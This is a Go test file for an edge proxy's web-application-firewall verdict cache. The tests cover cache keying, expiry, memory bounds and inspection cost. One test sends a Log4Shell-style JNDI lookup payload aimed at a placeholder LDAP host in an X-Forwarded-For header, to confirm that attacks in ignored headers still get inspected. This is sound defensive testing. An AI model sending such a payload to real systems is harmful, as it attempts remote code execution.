package edge

import (
	"context"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/evumi/berth/internal/core"
	"github.com/evumi/berth/internal/wafwire"
)

func TestVerdictIsRemembered(t *testing.T) {
	var asked atomic.Int64
	verdict := wafwire.Verdict{Action: "allow"}
	f := &scriptedWAF{inspect: func(context.Context) (wafwire.Verdict, error) { asked.Add(1); return verdict, nil }}
	srv, host, _ := wafHost(t, f, "closed")
	now := time.Now()
	srv.cfg.Now = func() time.Time { return now }
	send := func(method, uri, body string, h ...string) bool {
		r := httptest.NewRequest(method, "http://example.com"+uri, strings.NewReader(body))
		for i := 0; i < len(h); i += 2 {
			r.Header.Set(h[i], h[i+1])
		}
		return srv.inspectWAF(httptest.NewRecorder(), r, host, "r")
	}
	step := func(what string, want int64, send func() bool) {
		t.Helper()
		before := asked.Load()
		if !send() {
			t.Errorf("%s: refused", what)
		}
		if got := asked.Load() - before; got != want {
			t.Errorf("%s: %d inspections, want %d", what, got, want)
		}
	}
	step("first", 1, func() bool { return send("GET", "/a", "") })
	step("again", 0, func() bool { return send("GET", "/a", "") })
	step("another request number and address", 1, func() bool {
		return send("GET", "/a", "", "X-Request-Id", "0a1b", "X-Forwarded-For", "203.0.113.1", "Cf-Ray", "8f0123456789abcd-NRT")
	})
	step("... and another", 0, func() bool {
		return send("GET", "/a", "", "X-Request-Id", "99ff", "X-Forwarded-For", "2001:db8::1, 198.51.100.7", "Cf-Ray", "7f0123456789abcd-HKG")
	})
	step("an attack in such a header", 1, func() bool {
		return send("GET", "/a", "", "X-Request-Id", "99ff", "X-Forwarded-For", "${jndi:ldap://x.example}", "Cf-Ray", "7f0123456789abcd-HKG")
	})
	step("another query", 1, func() bool { return send("GET", "/a?b=1", "") })
	step("another method", 1, func() bool { return send("DELETE", "/a", "") })
	step("another header", 1, func() bool { return send("GET", "/a", "", "User-Agent", "x") })
	step("a body", 1, func() bool { return send("POST", "/a", "x=1") })
	step("the same body", 0, func() bool { return send("POST", "/a", "x=1") })
	step("another body", 1, func() bool { return send("POST", "/a", "x=2") })
	now = now.Add(wafVerdictTTL + time.Second)
	step("a minute later", 1, func() bool { return send("GET", "/a", "") })

	block := *host.waf
	block.Block = true
	host.waf = &block
	verdict = wafwire.Verdict{Action: "block", Matches: []core.WAFMatch{{RuleID: 942100}}}
	for range 3 {
		if send("GET", "/attack", "") {
			t.Error("a repeated attack got through")
		}
	}
	f.inspect = func(context.Context) (wafwire.Verdict, error) {
		asked.Add(1)
		return wafwire.Verdict{}, context.DeadlineExceeded
	}
	for range 2 {
		before := asked.Load()
		if send("GET", "/slow", ""); asked.Load() == before {
			t.Error("a failure was remembered")
		}
	}
}

func TestRequestKeyTellsFieldsApart(t *testing.T) {
	seen := map[wafRequestKey]string{}
	// What a header looks like in the key, sent as a body (chunked, so no header gives its length).
	asBody := []byte("\x04X-Zz\x01\x06attack")
	for name, r := range map[string]wafwire.Request{
		"plain":     {Method: "GET", URI: "/a"},
		"shifted":   {Method: "GE", URI: "T/a"},
		"profile":   {ProfileID: "p", Method: "GET", URI: "/a"},
		"host":      {Method: "GET", URI: "/a", Host: "h"},
		"header":    {Method: "GET", URI: "/a", Headers: http.Header{"A": {"b"}}},
		"two":       {Method: "GET", URI: "/a", Headers: http.Header{"A": {"b", ""}}},
		"two names": {Method: "GET", URI: "/a", Headers: http.Header{"A": {}, "B": {}}},
		"a header":  {Method: "GET", URI: "/a", Headers: http.Header{"A": {"b"}, "X-Zz": {"attack"}}},
		"as a body": {Method: "GET", URI: "/a", Headers: http.Header{"A": {"b"}}, Body: asBody},
		"body":      {Method: "GET", URI: "/a", Body: []byte("A")},
		"cut":       {Method: "GET", URI: "/a", Body: []byte("A"), Truncated: true},
	} {
		k := wafKey(&r)
		if other, ok := seen[k]; ok {
			t.Errorf("%s and %s are the same request", name, other)
		}
		seen[k] = name
	}
}

func TestVerdictMemoryIsBounded(t *testing.T) {
	var c wafVerdicts
	now := time.Now()
	for i := range 200_000 {
		c.put(wafKey(&wafwire.Request{URI: fmt.Sprint(i)}), wafwire.Verdict{Action: "allow"}, now)
	}
	n := 0
	for i := range c.shards {
		n += len(c.shards[i].now) + len(c.shards[i].old)
	}
	if n > 2*16*wafVerdictShare {
		t.Errorf("%d requests kept", n)
	}
	if _, ok := c.get(wafKey(&wafwire.Request{URI: "199999"}), now); !ok {
		t.Error("the newest is gone")
	}
}

// Heavy requests of one organization, or heavy ones of the same, must not make a plain request
// look too slow to inspect: under fail-open it passed without inspection.
func TestHeavyRequestsDoNotKeepPlainOnesOut(t *testing.T) {
	var c wafCost
	for range 100 {
		c.add("a", 16<<10, 50*time.Millisecond)
	}
	if !c.fits("a", 600, 20*time.Millisecond, 50*time.Millisecond) || !c.fits("b", 16<<10, 20*time.Millisecond, 50*time.Millisecond) {
		t.Error("kept out")
	}
	if n := headerBytes("/?"+strings.Repeat("a", 16<<10), http.Header{"Cookie": {strings.Repeat("b", 9000)}}); n < 25_000 {
		t.Errorf("address and headers count %d bytes", n)
	}
}

func BenchmarkKnownVerdict(b *testing.B) {
	r := wafwire.Request{ProfileID: strings.Repeat("a", 64), Method: "GET", URI: "/products/42?page=2", Protocol: "HTTP/2.0", Host: "shop.example", Headers: http.Header{
		"User-Agent": {"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"}, "Accept": {"text/html"}, "X-Forwarded-For": {"203.0.113.1"}, "Cookie": {strings.Repeat("c", 200)}}}
	var c wafVerdicts
	now := time.Now()
	c.put(wafKey(&r), wafwire.Verdict{Action: "allow"}, now)
	b.ReportAllocs()
	b.RunParallel(func(pb *testing.PB) {
		for pb.Next() {
			if _, ok := c.get(wafKey(&r), now); !ok {
				b.Error("unknown")
			}
		}
	})
}
